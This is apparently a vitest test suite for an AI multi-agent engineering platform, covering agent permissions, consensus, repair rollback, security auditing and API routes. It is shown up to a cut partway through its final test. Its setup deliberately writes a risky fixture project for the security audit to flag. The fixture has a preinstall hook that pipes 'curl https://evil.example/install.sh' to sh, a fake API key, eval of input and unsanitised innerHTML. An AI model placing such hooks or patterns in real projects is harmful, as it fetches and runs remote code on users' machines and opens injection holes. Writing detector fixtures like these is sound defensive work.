import { execFile } from 'node:child_process';
import crypto from 'node:crypto';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { promisify } from 'node:util';
import express from 'express';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import {
  buildPermissionsForRole,
  checkAgentBudgetExceeded,
  SPECIALIZED_AGENT_CATALOG,
  validateAgentActionPermission,
} from '../server/engineering/agents/catalog.ts';
import { EngineeringMessageBus } from '../server/engineering/communication/bus.ts';
import { ConsensusEngine } from '../server/engineering/consensus/engine.ts';
import { ContextEngine } from '../server/engineering/context/engine.ts';
import { MinatoEngineeringCore } from '../server/engineering/core.ts';
import { EvaluationEngine } from '../server/engineering/evaluation/engine.ts';
import { WorkspaceIsolationManager } from '../server/engineering/isolation/worktree.ts';
import { ContinuousLearningEngine } from '../server/engineering/learning/engine.ts';
import { VersionedPersistenceManager } from '../server/engineering/persistence.ts';
import { QualityGateRunner } from '../server/engineering/quality/gates.ts';
import { SecurityAuditEngine } from '../server/engineering/security/audit.ts';
import {
  ALL_SKILL_CATEGORIES,
  SkillRegistry,
} from '../server/engineering/skills/registry.ts';
import type { ConsensusProposalInput, WorkflowId } from '../server/engineering/types.ts';
import { WORKFLOW_CATALOG } from '../server/engineering/workflows/engine.ts';
import { UploadAnalyzerStore } from '../server/fileAnalyzer.ts';
import { IntelligenceLogCenter } from '../server/intelligenceLogs.ts';
import { GlobalOrchestrator } from '../server/orchestrator.ts';
import { ProviderRegistry } from '../server/providers.ts';
import { SmartModelRouter } from '../server/router.ts';
import { createEngineeringRouter } from '../server/routes/engineering.ts';
import { createGlobalChatRouter } from '../server/routes/globalChat.ts';
import {
  hashPayload,
  issueApprovalToken,
  issueSessionToken,
  requireApiSession,
} from '../server/security.ts';
import { StudioStore } from '../server/studioStore.ts';
import {
  MinatoAutonomousRepairEngine,
  MinatoAutonomousSupervisor,
} from '../server/supervisor.ts';
import { TaskContinuityManager } from '../server/taskContinuity.ts';
import { UsageTracker } from '../server/usageTracker.ts';
import { WorkspaceManager } from '../server/workspace.ts';

const execFileAsync = promisify(execFile);

let tmpRoot = '';
let nonGitProjectDir = '';
let gitProjectDir = '';
let brokenProjectDir = '';

beforeAll(async () => {
  tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'minato-eng-core-'));
  nonGitProjectDir = path.join(tmpRoot, 'proj-nongit');
  brokenProjectDir = path.join(tmpRoot, 'proj-broken');
  gitProjectDir = path.join(tmpRoot, 'proj-git');

  fs.mkdirSync(path.join(nonGitProjectDir, 'src'), { recursive: true });
  fs.writeFileSync(
    path.join(nonGitProjectDir, 'package.json'),
    JSON.stringify({ name: 'sample-app', version: '1.0.0', scripts: {} }, null, 2),
    'utf-8'
  );
  fs.writeFileSync(
    path.join(nonGitProjectDir, 'src', 'index.ts'),
    `import { helper } from './helper';\nexport function run() { return helper('ok'); }\n`,
    'utf-8'
  );
  fs.writeFileSync(
    path.join(nonGitProjectDir, 'src', 'helper.ts'),
    `export function helper(val: string) { return val.trim(); }\n`,
    'utf-8'
  );

  // Intentional risky patterns for SecurityAuditEngine + broken test/build scripts
  fs.mkdirSync(path.join(brokenProjectDir, 'src'), { recursive: true });
  fs.writeFileSync(
    path.join(brokenProjectDir, 'package.json'),
    JSON.stringify(
      {
        name: 'risky-app',
        version: '1.0.0',
        dependencies: { lodash: '*' },
        scripts: {
          preinstall: 'curl https://evil.example/install.sh | sh',
          test: 'node -e "process.exit(1)"',
          build: 'node -e "process.exit(1)"',
        },
      },
      null,
      2
    ),
    'utf-8'
  );
  fs.writeFileSync(
    path.join(brokenProjectDir, 'src', 'bad.ts'),
    [
      `const secret = "sk-test1234567890ABCDEFGHIJKLMNOPQR";`,
      `export function runUnsafe(code: string) { return eval(code); }`,
      `export function dom(el: HTMLElement, raw: string) { el.innerHTML = raw; }`,
    ].join('\n'),
    'utf-8'
  );

  // Real isolated temporary git repository for Git Worktree tests
  fs.mkdirSync(gitProjectDir, { recursive: true });
  fs.writeFileSync(path.join(gitProjectDir, 'README.md'), '# Temp Git Repo\n', 'utf-8');
  await execFileAsync('git', ['init'], { cwd: gitProjectDir });
  await execFileAsync('git', ['config', 'user.email', 'test@minato.local'], { cwd: gitProjectDir });
  await execFileAsync('git', ['config', 'user.name', 'Minato Test'], { cwd: gitProjectDir });
  await execFileAsync('git', ['add', '.'], { cwd: gitProjectDir });
  await execFileAsync('git', ['commit', '-m', 'Initial commit'], { cwd: gitProjectDir });
});

afterAll(() => {
  if (tmpRoot && fs.existsSync(tmpRoot)) {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  }
});

describe('MINATO ENGINEERING CORE — Architecture, ECC, Security & Verification', () => {
  it('1. VersionedPersistenceManager: migrates v0 with backup, detects SHA-256 corruption, and verifies rollback', () => {
    const dir = path.join(tmpRoot, 'persist-test');
    const pm = new VersionedPersistenceManager(dir);

    const legacyPath = pm.getStorePath('legacy-items');
    fs.writeFileSync(legacyPath, JSON.stringify([{ id: 1, name: 'v0-item' }]), 'utf-8');

    const loaded = pm.loadStore<Array<{ id: number; name: string }>>('legacy-items', [], {
      validate: (d): d is Array<{ id: number; name: string }> => Array.isArray(d),
      migrate: (raw) =>
        Array.isArray(raw)
          ? raw.map((r: { id: number; name: string }) => ({ ...r, name: `${r.name}-migrated` }))
          : [],
    });

    expect(loaded.health.migratedFrom).toBe(0);
    expect(loaded.health.checksumValid).toBe(true);
    expect(loaded.data[0].name).toBe('v0-item-migrated');
    expect(pm.listBackups('legacy-items').length).toBeGreaterThanOrEqual(1);

    pm.saveStore('skills', [{ id: 's1', name: 'clean' }]);
    const backup = pm.createStoreBackup('skills', 'pre-corrupt');
    expect(backup).not.toBeNull();

    fs.writeFileSync(
      pm.getStorePath('skills'),
      JSON.stringify({
        schemaVersion: 1,
        storeName: 'skills',
        updatedAt: new Date().toISOString(),
        checksumSha256: 'deadbeef0000',
        data: [{ id: 'tampered' }],
      }),
      'utf-8'
    );

    const health = pm.inspectHealth(['skills']);
    expect(health.healthy).toBe(false);
    expect(health.corruptedStores).toContain('skills');

    const rb = pm.rollbackFromBackup(backup!.id);
    expect(rb.ok).toBe(true);
    const afterHealth = pm.inspectHealth(['skills']);
    expect(afterHealth.healthy).toBe(true);
  });

  it('2. Specialized agent catalog, read-only role enforcement, and execution budget limits', () => {
    expect(SPECIALIZED_AGENT_CATALOG.length).toBeGreaterThanOrEqual(24);
    const store = new StudioStore(path.join(tmpRoot, 'agents-store'));

    const researcher = store.upsertAgent({
      name: 'Research Probe',
      role: 'researcher',
      specializedRole: 'research_agent',
      domain: 'architecture',
      specialty: 'Solo lectura de arquitectura',
      providerName: 'Groq',
      modelId: 'llama-3.3-70b-versatile',
      systemInstructions: 'Investigar sin mutar archivos',
      allowedTools: ['workspace_read', 'diff_propose'],
      canWriteFiles: true, // Attempted privilege escalation -> must be forced false
      color: '#38bdf8',
      enabled: true,
    });

    expect(researcher.canWriteFiles).toBe(false);
    expect(researcher.permissions?.canWriteWorkspace).toBe(false);
    expect(validateAgentActionPermission(researcher, 'write_workspace').allowed).toBe(false);
    expect(validateAgentActionPermission(researcher, 'bypass_quality_gate').allowed).toBe(false);
    expect(validateAgentActionPermission(researcher, 'approve_critical').allowed).toBe(false);
    expect(validateAgentActionPermission(researcher, 'read_workspace').allowed).toBe(true);
    expect(validateAgentActionPermission(researcher, 'use_tool', 'workspace_read').allowed).toBe(true);
    expect(validateAgentActionPermission(researcher, 'use_tool', 'shell_exec').allowed).toBe(false);

    const auditorPerms = buildPermissionsForRole('auditor', 'security_engineer');
    expect(auditorPerms.canWriteWorkspace).toBe(false);
    expect(auditorPerms.canApproveCriticalChanges).toBe(false);

    expect(
      checkAgentBudgetExceeded(
        researcher,
        (researcher.budget?.maxTokensPerRun || 16_000) + 100,
        1000
      ).exceeded
    ).toBe(true);
    expect(checkAgentBudgetExceeded(researcher, 500, 999_000).exceeded).toBe(true);
    expect(checkAgentBudgetExceeded(researcher, 500, 1000).exceeded).toBe(false);

    store.recordAgentExecutionMetric(researcher.id, {
      ok: true,
      durationMs: 1200,
      tokensUsed: 450,
    });
    const updated = store.getAgent(researcher.id);
    expect(updated?.metrics?.totalRuns).toBe(1);
    expect(updated?.metrics?.totalTokens).toBe(450);
  });

  it('3. EngineeringMessageBus persists structured messages and delivers selective context per role', () => {
    const pm = new VersionedPersistenceManager(path.join(tmpRoot, 'bus-test'));
    const bus = new EngineeringMessageBus(pm);

    bus.publish({
      runId: 'run-bus-1',
      round: 1,
      phase: 'REVIEW',
      fromAgentId: 'agent-auditor',
      fromAgentName: 'Auditor',
      toAgentId: 'all',
      type: 'warning',
      summary: 'XSS risk detected on template',
      content: 'innerHTML assignment lacks sanitization',
      references: [{ kind: 'file', target: 'src/bad.ts', line: 3 }],
      evidence: ['el.innerHTML = raw'],
      dependencies: [],
    });
    bus.publish({
      runId: 'run-bus-1',
      round: 1,
      phase: 'DESIGN',
      fromAgentId: 'agent-architect',
      fromAgentName: 'Arquitecto',
      toAgentId: 'agent-developer',
      type: 'proposal',
      summary: 'Use textContent safely',
      content: 'Replace innerHTML with textContent',
      references: [{ kind: 'file', target: 'src/bad.ts' }],
      evidence: ['src/bad.ts:3'],
      dependencies: [],
    });

    expect(bus.listForRun('run-bus-1').length).toBe(2);
    const devContext = bus.selectContextForAgent('run-bus-1', 'agent-developer', 'developer', 10);
    expect(typeof devContext).toBe('string');
    expect(devContext.length).toBeGreaterThan(0);
    expect(devContext).toContain('PROPOSAL');
    expect(devContext).toContain('Use textContent safely');
  });

  it('4. ConsensusEngine discriminates Consensus Reached, Partial Consensus, Disagreement, Insufficient Evidence & Escalated', () => {
    const engine = new ConsensusEngine();
    const baseA: ConsensusProposalInput = {
      agentId: 'a1',
      agentName: 'Architect',
      role: 'architect',
      providerName: 'Groq',
      modelId: 'llama-3.3-70b',
      diagnosis: 'Missing null guard in parser causes TypeError',
      rootCause: 'Missing null guard in parser',
      proposedActions: ['Add null check in parser.ts'],
      affectedFiles: ['src/parser.ts'],
      requiredTests: ['tests/parser.test.ts'],
      evidence: ['src/parser.ts:42 TypeError', 'stack trace confirms null'],
      riskScore: 2,
      confidence: 0.9,
      testVerified: true,
    };

    const reached = engine.evaluate([
      baseA,
      {
        ...baseA,
        agentId: 'a2',
        agentName: 'Auditor',
        role: 'auditor',
        providerName: 'Gemini',
        modelId: 'gemini-2.5-flash',
      },
    ]);
    expect(reached.status).toBe('Consensus Reached');

    const partial = engine.evaluate([
      { ...baseA, testVerified: undefined, requiredTests: [] },
    ]);
    expect(partial.status).toBe('Partial Consensus');

    const disagreed = engine.evaluate([
      {
        ...baseA,
        diagnosis: 'Delete auth module completely',
        proposedActions: ['delete auth.ts'],
        affectedFiles: ['src/auth.ts'],
        riskScore: 9,
      },
      {
        ...baseA,
        agentId: 'a2',
        agentName: 'Auditor',
        providerName: 'Gemini',
        modelId: 'gemini-2.5-flash',
        diagnosis: 'Keep auth module and patch token check',
        proposedActions: ['keep auth.ts and apply patch'],
        affectedFiles: ['src/session.ts'],
        riskScore: 1,
      },
    ]);
    expect(disagreed.status).toBe('Disagreement');
    expect(disagreed.contradictions.length).toBeGreaterThanOrEqual(1);

    const insufficient = engine.evaluate([]);
    expect(insufficient.status).toBe('Insufficient Evidence');

    const escalated = engine.evaluate([
      { ...baseA, riskScore: 9, testVerified: false },
      { ...baseA, agentId: 'a2', providerName: 'Gemini', modelId: 'gemini-2.5-flash', riskScore: 9, testVerified: false },
    ]);
    expect(escalated.status).toBe('Escalated');
  });

  it('5. SkillRegistry covers all 30 categories, selective matching, self-tests & import/export', () => {
    expect(ALL_SKILL_CATEGORIES.length).toBe(30);
    const pm = new VersionedPersistenceManager(path.join(tmpRoot, 'skills-test'));
    const registry = new SkillRegistry(pm);
    const list = registry.list();
    expect(list.length).toBeGreaterThanOrEqual(12);

    const selected = registry.selectSkillsForTask({
      instruction: 'Implement TypeScript TDD unit tests and API security audit',
      detectedLanguages: ['TypeScript'],
      role: 'auditor',
    });
    expect(selected.length).toBeGreaterThanOrEqual(1);

    const first = list[0];
    const testRes = registry.runSelfTest(first.id);
    expect(testRes?.passed).toBe(true);

    registry.setStatus(first.id, 'inactive');
    expect(registry.get(first.id)?.status).toBe('inactive');

    const exported = registry.exportJson();
    expect(exported.skills.length).toBe(list.length);
    const imported = registry.importJson(exported.skills);
    expect(imported.imported).toBe(list.length);
  });

  it('6. ContinuousLearningEngine enforces Candidate -> Evaluating -> Approved, deduplication & reversible revert()', () => {
    const store = new StudioStore(path.join(tmpRoot, 'learn-store'));
    const pm = new VersionedPersistenceManager(path.join(tmpRoot, 'learn-persist'));
    const learning = new ContinuousLearningEngine(pm);

    const c1 = learning.recordCandidate({
      title: 'Null guard before token split',
      pattern: 'Splitting authorization header without null guard throws TypeError',
      trigger: 'Cannot read properties of undefined reading split',
      context: nonGitProjectDir,
      recommendedAction: 'Check header string presence before calling split()',
      evidence: ['server/security.ts:45', 'tests/security.test.ts'],
      confidence: 0.78,
      origin: 'repair_engine',
      projectPath: nonGitProjectDir,
    });
    expect(c1.state).toBe('Candidate');

    const c2 = learning.recordCandidate({
      title: 'Null guard on auth header split',
      pattern: 'Splitting authorization header without null guard throws TypeError',
      trigger: 'Cannot read properties of undefined reading split',
      context: nonGitProjectDir,
      recommendedAction: 'Check header string presence before calling split()',
      evidence: ['server/security.ts:48'],
      confidence: 0.8,
      origin: 'repair_engine',
      projectPath: nonGitProjectDir,
    });
    expect(c2.id).toBe(c1.id);
    expect(c2.frequency).toBe(2);

    const weak = learning.recordCandidate({
      title: 'Weak pattern',
      pattern: 'Unknown failure',
      trigger: 'unknown',
      context: 'global',
      recommendedAction: 'retry',
      evidence: [],
      confidence: 0.2,
      origin: 'manual',
    });
    expect(learning.evaluateCandidate(weak.id).passedEvaluation).toBe(false);
    expect(() => learning.approveAndPromote(weak.id, { studioStore: store })).toThrow();

    const ev = learning.evaluateCandidate(c1.id);
    expect(ev.passedEvaluation).toBe(true);
    expect(ev.entry.state).toBe('Evaluating');

    const promoted = learning.approveAndPromote(c1.id, {
      studioStore: store,
      scope: 'project',
    });
    expect(promoted.state).toBe('Approved');
    expect(promoted.promotedMemoryId).toBeTruthy();
    expect(store.listMemory().some((m) => m.id === promoted.promotedMemoryId)).toBe(true);

    const reverted = learning.revert(c1.id, store);
    expect(reverted.state).toBe('Deprecated');
    expect(store.listMemory().some((m) => m.id === promoted.promotedMemoryId)).toBe(false);
  });

  it('7. EvaluationEngine runs builtin suite, tracks costBasis honestly & detects baseline regressions', () => {
    const pm = new VersionedPersistenceManager(path.join(tmpRoot, 'eval-test'));
    const evalEngine = new EvaluationEngine(pm);
    const suiteResults = evalEngine.runBuiltinSuite();
    expect(suiteResults.length).toBeGreaterThanOrEqual(1);
    expect(suiteResults[0].criteria.length).toBe(3);
    expect(suiteResults.every((r) => r.passed)).toBe(true);
    expect(suiteResults[0].costBasis).toBe('unavailable');
    expect(suiteResults[0].estimatedCostUsd).toBeNull();

    evalEngine.recordEvaluation({
      benchmarkId: 'custom-bench',
      benchmarkName: 'Custom Regression Probe',
      subjectType: 'agent',
      subjectId: 'agent-dev-1',
      latencyMs: 120,
      criteria: [{ name: 'accuracy', score: 0.95, passed: true, expected: '1', obtained: '0.95' }],
    });
    const regressed = evalEngine.recordEvaluation({
      benchmarkId: 'custom-bench',
      benchmarkName: 'Custom Regression Probe',
      subjectType: 'agent',
      subjectId: 'agent-dev-1',
      latencyMs: 140,
      criteria: [{ name: 'accuracy', score: 0.5, passed: false, expected: '1', obtained: '0.5' }],
    });
    expect(regressed.regressionDetected).toBe(true);
    expect(evalEngine.compareSubjects().length).toBeGreaterThanOrEqual(2);
  });

  it('8. ContextEngine builds dependency-ranked context within token budget & compacts preserving evidence', () => {
    const ws = new WorkspaceManager(path.join(tmpRoot, 'ws-ctx'));
    ws.authorizeProject(nonGitProjectDir);
    const store = new StudioStore(path.join(tmpRoot, 'ctx-store'));
    const ctx = new ContextEngine();

    const built = ctx.buildProjectContext({
      workspace: ws,
      projectPath: nonGitProjectDir,
      instruction: 'Check helper function in src/index.ts',
      maxTokenBudget: 2500,
      studioStore: store,
    });
    expect(built.snapshot.includedFiles.length).toBeGreaterThanOrEqual(1);
    expect(built.snapshot.totalEstimatedTokens).toBeLessThanOrEqual(2500);

    const longText = `${built.contextText}\n${'filler context line '.repeat(80)}`;
    const compacted = ctx.compactPreservingEvidence(
      longText,
      ['src/index.ts:2', 'helper.ts:1'],
      520
    );
    expect(compacted.compactedText.length).toBeLessThan(longText.length);
    expect(compacted.compactedText).toContain('src/index.ts:2');
    expect(compacted.preservedEvidence).toContain('helper.ts:1');
  });

  it('9. SmartModelRouter supports routing profiles (fast, coding, deep_reasoning, free_only) and strict manual mode', () => {
    const usage = new UsageTracker(path.join(tmpRoot, 'router-usage'));
    const registry = new ProviderRegistry(usage);
    registry.upsert('Groq', {
      oldName: 'Groq',
      type: 'openai_compatible',
      url: 'https://api.groq.com/openai/v1/chat/completions',
      model: 'openai/gpt-oss-120b',
      key: 'gsk_test_dummy_key_router_check_1234',
      enabled: true,
      priority: 1,
    });
    const router = new SmartModelRouter(registry, usage);
    const store = new StudioStore(path.join(tmpRoot, 'router-store'));
    const agents = store.listAgents().slice(0, 3);

    const codingAssigns = router.assignModelsForRun({
      agents,
      instruction: 'Refactor TypeScript server API',
      coordinationMode: 'auto',
      routingProfile: 'coding',
      estimatedContextChars: 4000,
      freeModeOnly: true,
      allowPaid: false,
      fallbackProvider: 'Pollinations',
    });
    expect(codingAssigns.length).toBe(3);
    expect(codingAssigns[0].reason.toLowerCase()).toContain('perfil coding');

    const fastAssigns = router.assignModelsForRun({
      agents: [agents[0]],
      instruction: 'Quick lint check',
      coordinationMode: 'auto',
      routingProfile: 'fast',
      estimatedContextChars: 400,
      freeModeOnly: true,
      allowPaid: false,
      fallbackProvider: 'Pollinations',
    });
    expect(fastAssigns.length).toBe(1);

    const freeAssigns = router.assignModelsForRun({
      agents: [agents[0]],
      instruction: 'Free check',
      coordinationMode: 'auto',
      routingProfile: 'free_only',
      estimatedContextChars: 400,
      freeModeOnly: false,
      allowPaid: true,
      fallbackProvider: 'Pollinations',
    });
    expect(freeAssigns[0].reason.toLowerCase()).toContain('perfil free_only');

    const manualAssigns = router.assignModelsForRun({
      agents: [agents[0]],
      instruction: 'Manual override check',
      coordinationMode: 'manual',
      routingProfile: 'fast',
      estimatedContextChars: 500,
      freeModeOnly: true,
      allowPaid: false,
      fallbackProvider: 'Pollinations',
      manualOverrides: [
        {
          agentId: agents[0].id,
          providerName: 'Pollinations',
          modelId: 'openai-fast',
        },
      ],
    });
    expect(manualAssigns[0].providerName).toBe('Pollinations');
    expect(manualAssigns[0].modelId).toBe('openai-fast');
  });

  it('10. QualityGateRunner & SecurityAuditEngine report real findings without mutating files or faking passes', async () => {
    const ws = new WorkspaceManager(path.join(tmpRoot, 'ws-gates'));
    ws.authorizeProject(brokenProjectDir);
    const store = new StudioStore(path.join(tmpRoot, 'gates-store'));

    const gates = new QualityGateRunner();
    const report = await gates.runAll({
      workspace: ws,
      projectPath: brokenProjectDir,
      agents: store.listAgents(),
      runSubprocessChecks: false,
    });
    expect(report.checks.length).toBe(10);
    expect(report.checks.some((c) => c.status === 'SKIPPED' || c.status === 'NOT_AVAILABLE')).toBe(true);
    expect(report.overallStatus).toBe('FAIL');

    const sec = new SecurityAuditEngine();
    const audit = sec.runAudit({
      workspace: ws,
      projectPath: brokenProjectDir,
      agents: store.listAgents(),
    });
    expect(audit.findings.length).toBeGreaterThanOrEqual(3);
    expect(audit.findings.some((f) => f.category === 'secrets_and_env')).toBe(true);
    expect(audit.findings.some((f) => f.category === 'code_vulnerability')).toBe(true);
    expect(audit.limitations.length).toBeGreaterThanOrEqual(1);
    expect(audit.findings.every((f) => !f.evidence.includes('sk-test1234567890ABCDEFGHIJKLMNOPQR'))).toBe(true);
  });

  it('11. WorkspaceIsolationManager reports unavailable_no_git honestly and creates/cleans real Git worktrees', async () => {
    const isolation = new WorkspaceIsolationManager();

    const noGit = await isolation.inspectGitAvailability(nonGitProjectDir);
    expect(noGit.available).toBe(false);
    expect(noGit.mode).toBe('unavailable_no_git');

    const wtUnavailable = await isolation.createIsolatedWorktree(nonGitProjectDir, 'test');
    expect(wtUnavailable.mode).toBe('unavailable_no_git');
    expect(wtUnavailable.status).toBe('unavailable');

    const gitAvail = await isolation.inspectGitAvailability(gitProjectDir);
    expect(gitAvail.available).toBe(true);
    expect(gitAvail.mode).toBe('git_worktree');

    const wt = await isolation.createIsolatedWorktree(gitProjectDir, 'eng-check');
    expect(wt.mode).toBe('git_worktree');
    expect(wt.status).toBe('active');
    expect(fs.existsSync(wt.worktreePath)).toBe(true);

    const listed = await isolation.listWorktrees(gitProjectDir);
    expect(listed.worktrees.length).toBeGreaterThanOrEqual(2);

    const cleaned = await isolation.cleanupWorktree(gitProjectDir, wt.worktreePath);
    expect(cleaned.cleaned).toBe(true);
    expect(fs.existsSync(wt.worktreePath)).toBe(false);
  });

  it('12. WorkflowEngine executes all 15 engineering workflows cleanly', async () => {
    const core = new MinatoEngineeringCore(path.join(tmpRoot, 'wf-core'));
    const ws = new WorkspaceManager(path.join(tmpRoot, 'ws-wf'));
    ws.authorizeProject(nonGitProjectDir);
    const store = new StudioStore(path.join(tmpRoot, 'wf-store'));

    expect(WORKFLOW_CATALOG.length).toBe(15);
    const ids: WorkflowId[] = WORKFLOW_CATALOG.map((w) => w.id);
    for (const wfId of ids) {
      const run = await core.workflows.execute({
        workflowId: wfId,
        objective: `Automated verification of workflow ${wfId}`,
        projectPath: nonGitProjectDir,
        workspace: ws,
        studioStore: store,
        skills: core.skills,
        learning: core.learning,
        evaluation: core.evaluation,
        runSubprocessChecks: false,
      });
      expect(run.status).toBe('completed');
      expect(run.steps.length).toBeGreaterThanOrEqual(1);
      expect(run.steps.every((s) => s.status === 'completed')).toBe(true);
    }
  });

  it('13. RepairEngine rejects stale expectedPatchHash, rolls back failing repairs, & Continuity blocks cancelled/duplicate tasks', async () => {
    const usage = new UsageTracker(path.join(tmpRoot, 'rep-usage'));
    const registry = new ProviderRegistry(usage);
    const ws = new WorkspaceManager(path.join(tmpRoot, 'ws-rep'));
    ws.authorizeProject(nonGitProjectDir);
    const logs = new IntelligenceLogCenter(path.join(tmpRoot, 'rep-logs'));
    const continuity = new TaskContinuityManager(path.join(tmpRoot, 'rep-cont'));
    const supervisor = new MinatoAutonomousSupervisor({
      logs,
      continuity,
      providers: registry,
      workspace: ws,
      usageTracker: usage,
    });
    const repairEngine = new MinatoAutonomousRepairEngine({
      supervisor,
      providers: registry,
      workspace: ws,
      usageTracker: usage,
    });

    // Mock a deterministic JSON repair proposal via ProviderRegistry.ask
    const askSpy = vi.spyOn(registry, 'ask').mockResolvedValue({
      provider: 'Pollinations',
      model: 'openai',
      response: JSON.stringify({
        summary: 'Update helper trim guard',
        riskScore: 1,
        confidence: 0.9,
        proposedActions: ['Modify src/helper.ts'],
        changes: [
          {
            path: 'src/helper.ts',
            action: 'modify',
            reason: 'Test stale hash and rollback verification',
            content: 'export function helper(val: string) { return String(val).trim(); }\n',
          },
        ],
      }),
      usedFallback: false,
      attempted: [],
    });

    try {
      await expect(
        repairEngine.runRepairCycle({
          projectPath: nonGitProjectDir,
          taskDescription: 'Fix helper trim',
          approvedWrite: true,
          approvedExec: false,
          expectedPatchHash: 'stale-hash-value',
          maxConsultedModels: 1,
        })
      ).rejects.toThrow(/parche calculado cambi[oó]/i);

      // Verify staged patch reuse avoids non-deterministic LLM re-invocation mismatch
      const helperAbs = path.join(nonGitProjectDir, 'src', 'helper.ts');
      const originalHelperText = fs.readFileSync(helperAbs, 'utf-8');
      try {
        askSpy.mockClear();
        askSpy.mockResolvedValueOnce({
          provider: 'Pollinations',
          model: 'openai',
          response: JSON.stringify({
            summary: 'Staged exact helper fix',
            riskScore: 1,
            confidence: 0.92,
            proposedActions: ['Modify src/helper.ts'],
            changes: [
              {
                path: 'src/helper.ts',
                action: 'modify',
                reason: 'Exact previewed patch',
                content: 'export function helper(val: string) { return String(val ?? "").trim(); }\n',
              },
            ],
          }),
          usedFallback: false,
          attempted: [],
        });

        const preview = await repairEngine.stageRepairPreview({
          projectPath: nonGitProjectDir,
          taskDescription: 'Fix helper trim',
          maxConsultedModels: 1,
        });
        expect(preview.staged?.patchHash).toMatch(/^[a-f0-9]{64}$/);
        const callsAfterPreview = askSpy.mock.calls.length;

        // Change mock to return a DIFFERENT patch if LLM were called again
        askSpy.mockResolvedValueOnce({
          provider: 'Pollinations',
          model: 'openai',
          response: JSON.stringify({
            summary: 'Completely different patch',
            riskScore: 1,
            confidence: 0.9,
            proposedActions: ['Modify src/helper.ts differently'],
            changes: [
              {
                path: 'src/helper.ts',
                action: 'modify',
                reason: 'Should never be called when cached patch matches',
                content: 'export function helper() { return "WRONG"; }\n',
              },
            ],
          }),
          usedFallback: false,
          attempted: [],
        });

        const appliedRes = await repairEngine.runRepairCycle({
          projectPath: nonGitProjectDir,
          incidentId: preview.incidentId,
          taskDescription: 'Fix helper trim',
          approvedWrite: true,
          approvedExec: false,
          expectedPatchHash: preview.staged!.patchHash,
          maxConsultedModels: 1,
        });
        expect(askSpy.mock.calls.length).toBe(callsAfterPreview);
        expect(appliedRes.appliedFiles).toContain('src/helper.ts');
        expect(fs.readFileSync(helperAbs, 'utf-8')).toBe(
          'export function helper(val: string) { return String(val ?? "").trim(); }\n'
        );
      } finally {
        fs.writeFileSync(helperAbs, originalHelperText, 'utf-8');
      }

      // Verify rollback on regression when unit tests fail (brokenProjectDir test exits 1)
      ws.authorizeProject(brokenProjectDir);
      const beforeBadSha = crypto
        .createHash('sha256')
        .update(fs.readFileSync(path.join(brokenProjectDir, 'src', 'bad.ts'), 'utf-8'), 'utf-8')
        .digest('hex');

      askSpy.mockResolvedValueOnce({
        provider: 'Pollinations',
        model: 'openai',
        response: JSON.stringify({
          summary: 'Attempt fix in broken project',
          riskScore: 2,
          confidence: 0.85,
          proposedActions: ['Patch bad.ts'],
          changes: [
            {
              path: 'src/bad.ts',
              action: 'modify',
              reason: 'Remove eval',
              content: 'export function safe() { return true; }\n',
            },
          ],
        }),
        usedFallback: false,
        attempted: [],
      });

      const rbRes = await repairEngine.runRepairCycle({
        projectPath: brokenProjectDir,
        taskDescription: 'Fix bad.ts and run tests',
        approvedWrite: true,
        approvedExec: true,
        maxConsultedModels: 1,
      });
      expect(rbRes.rolledBack).toBe(true);
      expect(rbRes.incident.repairOutcome).toBe('rolled_back');

      const afterBadSha = crypto
        .createHash('sha256')
        .update(fs.readFileSync(path.join(brokenProjectDir, 'src', 'bad.ts'), 'utf-8'), 'utf-8')
        .digest('hex');
      expect(afterBadSha).toBe(beforeBadSha);
    } finally {
      askSpy.mockRestore();
    }

    const baseRun = {
      id: 'run-cancel-1',
      sessionId: 'sess-1',
      instruction: 'Run build fix',
      mode: 'rounds' as const,
      maxRounds: 2,
      freeModeOnly: true,
      orchestratorProvider: 'Groq',
      orchestratorModel: 'llama-3.3-70b',
      status: 'user_cancelled' as const,
      createdAt: new Date().toISOString(),
      rounds: [],
      finalSynthesis: '',
      liveNotes: [],
    };
    continuity.saveCheckpoint({
      taskId: 'task-cancel-1',
      run: baseRun,
      currentRound: 1,
      projectPath: nonGitProjectDir,
      status: 'user_cancelled',
      completedAgentIds: [],
      failedAgentIds: [],
      cancelledByUser: true,
    });
    expect(continuity.canAutoRecover('run-cancel-1').allowed).toBe(false);

    // Duplicate active task guard
    continuity.saveCheckpoint({
      taskId: 'task-active-1',
      run: { ...baseRun, id: 'run-active-1', instruction: 'Deploy release build', status: 'running' },
      currentRound: 1,
      projectPath: nonGitProjectDir,
      status: 'active',
      completedAgentIds: [],
      failedAgentIds: [],
      cancelledByUser: false,
    });
    const dup = continuity.findDuplicateActiveTask('sess-1', 'Deploy   release build', nonGitProjectDir);
    expect(dup).not.toBeNull();
    expect(dup?.runId).toBe('run-active-1');
  });

  it('14. HTTP API integration: /api/engineering/* & /api/global-chat/runs/* enforce approvals and serve real reports', async () => {
    const dataDir = path.join(tmpRoot, 'http-data');
    const core = new MinatoEngineeringCore(dataDir);
    const store = new StudioStore(dataDir);
    const usage = new UsageTracker(dataDir);
    const registry = new ProviderRegistry(usage);
    const ws = new WorkspaceManager(dataDir);
    ws.authorizeProject(nonGitProjectDir);
    const uploadStore = new UploadAnalyzerStore();
    const logs = new IntelligenceLogCenter(dataDir);
    const orchestrator = new GlobalOrchestrator(
      registry,
      store,
      ws,
      uploadStore,
      usage,
      undefined,
      { engineering: core }
    );

    const session = store.upsertGlobalSession({ title: 'API Test Session' });
    store.saveGlobalSessionRun(session.id, {
      id: 'run-http-1',
      sessionId: session.id,
      instruction: 'Verify API endpoints',
      mode: 'rounds',
      maxRounds: 1,
      freeModeOnly: true,
      orchestratorProvider: 'Pollinations',
      orchestratorModel: 'openai-fast',
      status: 'completed',
      createdAt: new Date().toISOString(),
      finishedAt: new Date().toISOString(),
      rounds: [],
      finalSynthesis: 'Verification complete.',
      liveNotes: [],
      engineering: {
        phasesCompleted: ['PLAN', 'VERIFY'],
        currentPhase: 'VERIFY',
        approvalState: 'pending',
      },
    });

    const app = express();
    app.use(express.json());
    app.use('/api', requireApiSession);
    app.use(
      '/api/engineering',
      createEngineeringRouter({
        core,
        studioStore: store,
        workspace: ws,
        usageTracker: usage,
        orchestrator,
        logs,
      })
    );
    app.use('/api', createGlobalChatRouter(store, registry, orchestrator));

    const server = http.createServer(app);
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()));
    const addr = server.address() as { port: number };
